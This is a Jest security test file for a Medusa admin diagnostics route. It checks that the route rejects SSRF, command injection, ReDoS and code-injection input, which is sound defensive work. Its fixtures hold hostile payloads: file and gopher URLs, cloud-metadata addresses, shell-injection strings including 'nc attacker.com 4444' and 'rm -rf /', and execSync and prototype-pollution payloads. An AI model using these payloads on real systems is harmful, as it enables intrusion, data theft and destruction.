import {
  AuthenticatedMedusaRequest,
  MedusaResponse,
} from "@medusajs/framework/http"
import {
  ContainerRegistrationKeys,
  MedusaError,
} from "@medusajs/framework/utils"

jest.mock("dns/promises", () => ({
  lookup: jest.fn(),
}))

jest.mock("child_process", () => ({
  execFile: jest.fn(),
}))

import { lookup } from "dns/promises"
import { execFile } from "child_process"
import { GET, POST, PUT, PATCH } from "../route"

const mockLookup = lookup as jest.MockedFunction<typeof lookup>
const mockExecFile = execFile as unknown as jest.Mock

describe("admin/diagnostics/route", () => {
  let req: Partial<AuthenticatedMedusaRequest>
  let res: Partial<MedusaResponse>
  let json: jest.Mock
  let status: jest.Mock

  beforeEach(() => {
    jest.clearAllMocks()
    json = jest.fn()
    status = jest.fn().mockReturnValue({ json })
    res = { status, json } as any
    req = {
      query: {},
      body: {},
      scope: {
        resolve: jest.fn((key) => {
          if (key === ContainerRegistrationKeys.CONFIG_MODULE) {
            return {
              projectConfig: {
                diagnostics: { allowedHosts: ["allowed.example.com"] },
              },
            }
          }
          return undefined
        }),
      } as any,
    }
  })

  // ──────────────────────────────────────────────────────────────────────
  // CWE-918: Server-Side Request Forgery
  // ──────────────────────────────────────────────────────────────────────
  describe("GET /admin/diagnostics (SSRF protection)", () => {
    it("rejects file:// protocol", async () => {
      req.query = { url: "file:///etc/passwd" }

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Only http and https protocols are allowed")
    })

    it("rejects gopher:// protocol", async () => {
      req.query = { url: "gopher://localhost:6379/_FLUSHALL" }

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Only http and https protocols are allowed")
    })

    it("rejects hosts not in the allowlist", async () => {
      req.query = { url: "http://169.254.169.254/latest/meta-data/" }

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow(/not in the diagnostics allowlist/)
    })

    it("rejects allowlisted host that resolves to loopback (DNS rebinding)", async () => {
      req.query = { url: "https://allowed.example.com/" }
      mockLookup.mockResolvedValue([{ address: "127.0.0.1", family: 4 }] as any)

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Target resolves to a restricted address")
    })

    it("rejects allowlisted host that resolves to RFC1918 range", async () => {
      req.query = { url: "https://allowed.example.com/" }
      mockLookup.mockResolvedValue([{ address: "10.0.0.5", family: 4 }] as any)

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Target resolves to a restricted address")
    })

    it("rejects allowlisted host that resolves to link-local (cloud metadata)", async () => {
      req.query = { url: "https://allowed.example.com/" }
      mockLookup.mockResolvedValue([
        { address: "169.254.169.254", family: 4 },
      ] as any)

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Target resolves to a restricted address")
    })

    it("rejects IPv6 loopback", async () => {
      req.query = { url: "https://allowed.example.com/" }
      mockLookup.mockResolvedValue([{ address: "::1", family: 6 }] as any)

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Target resolves to a restricted address")
    })

    it("rejects IPv4-mapped IPv6 private address", async () => {
      req.query = { url: "https://allowed.example.com/" }
      mockLookup.mockResolvedValue([
        { address: "::ffff:192.168.1.1", family: 6 },
      ] as any)

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Target resolves to a restricted address")
    })

    it("rejects malformed URL", async () => {
      req.query = { url: "not a url" }

      await expect(
        GET(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid URL")
    })
  })

  // ──────────────────────────────────────────────────────────────────────
  // CWE-78: OS Command Injection
  // ──────────────────────────────────────────────────────────────────────
  describe("POST /admin/diagnostics (command injection protection)", () => {
    it("rejects port containing shell metacharacters", async () => {
      req.body = { host: "example.com", port: "443; cat /etc/passwd" }

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid port")
    })

    it("rejects port containing command substitution", async () => {
      req.body = { host: "example.com", port: "$(whoami)" }

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid port")
    })

    it("rejects port containing pipe", async () => {
      req.body = { host: "example.com", port: "443|nc attacker.com 4444" }

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid port")
    })

    it("rejects out-of-range port", async () => {
      req.body = { host: "example.com", port: "99999" }

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid port")
    })

    it("rejects host containing shell metacharacters", async () => {
      req.body = { host: "example.com; rm -rf /", port: "443" }

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("Invalid host format")
    })

    it("uses execFile (no shell) with arguments as array", async () => {
      req.body = { host: "example.com", port: "443" }
      mockLookup.mockResolvedValue([
        { address: "93.184.216.34", family: 4 },
      ] as any)
      mockExecFile.mockImplementation((_cmd, _args, _opts, cb) => {
        cb(null, "open", "")
      })

      await POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)

      expect(mockExecFile).toHaveBeenCalledWith(
        "nc",
        ["-zv", "-w", "3", "example.com", "443"],
        expect.any(Object),
        expect.any(Function)
      )
    })

    it("rejects host resolving to private IP", async () => {
      req.body = { host: "internal.corp", port: "443" }
      mockLookup.mockResolvedValue([
        { address: "192.168.1.10", family: 4 },
      ] as any)

      await expect(
        POST(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("restricted or unresolvable")
    })
  })

  // ──────────────────────────────────────────────────────────────────────
  // CWE-1333: Regular Expression Denial of Service
  // ──────────────────────────────────────────────────────────────────────
  describe("PUT /admin/diagnostics (ReDoS protection)", () => {
    it("handles catastrophic-backtracking input in bounded time", async () => {
      // Classic ReDoS payload for /^([a-zA-Z]+\s?)+$/
      req.body = { name: "a".repeat(50) + "!" }

      const start = Date.now()
      await PUT(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      const elapsed = Date.now() - start

      expect(elapsed).toBeLessThan(100)
      expect(json).toHaveBeenCalledWith({
        valid: false,
        name: "a".repeat(50) + "!",
      })
    })

    it("rejects names exceeding length cap", async () => {
      req.body = { name: "a".repeat(201) }

      await PUT(req as AuthenticatedMedusaRequest, res as MedusaResponse)

      expect(json).toHaveBeenCalledWith(
        expect.objectContaining({ valid: false })
      )
    })

    it("still accepts valid names", async () => {
      req.body = { name: "John Doe" }

      await PUT(req as AuthenticatedMedusaRequest, res as MedusaResponse)

      expect(json).toHaveBeenCalledWith({ valid: true, name: "John Doe" })
    })
  })

  // ──────────────────────────────────────────────────────────────────────
  // CWE-94 / CWE-95: Code Injection via new Function()
  // ──────────────────────────────────────────────────────────────────────
  describe("PATCH /admin/diagnostics (RCE protection)", () => {
    it("rejects JavaScript expression payload", async () => {
      req.body = {
        config:
          "(process.mainModule.require('child_process').execSync('id').toString())",
      }

      await expect(
        PATCH(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("config must be valid JSON")
    })

    it("rejects IIFE payload", async () => {
      req.body = {
        config: "(function(){require('fs').writeFileSync('/tmp/pwn','x')})()",
      }

      await expect(
        PATCH(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow("config must be valid JSON")
    })

    it("rejects non-flat JSON (nested objects could hide prototype pollution)", async () => {
      req.body = { config: '{"a":{"__proto__":{"polluted":true}}}' }

      await expect(
        PATCH(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow(
        "config must be a flat object of string/number/boolean values"
      )
    })

    it("accepts valid flat JSON config", async () => {
      req.body = { config: '{"key":"value","count":42,"enabled":true}' }

      await PATCH(req as AuthenticatedMedusaRequest, res as MedusaResponse)

      expect(json).toHaveBeenCalledWith({
        imported: true,
        keys: ["key", "count", "enabled"],
      })
    })

    it("does not execute code — process is unchanged after payload", async () => {
      const sentinel = "__diagnostics_rce_sentinel__"
      delete (global as any)[sentinel]
      req.body = { config: `(global["${sentinel}"]=true,{})` }

      await expect(
        PATCH(req as AuthenticatedMedusaRequest, res as MedusaResponse)
      ).rejects.toThrow(MedusaError)

      expect((global as any)[sentinel]).toBeUndefined()
    })
  })
})
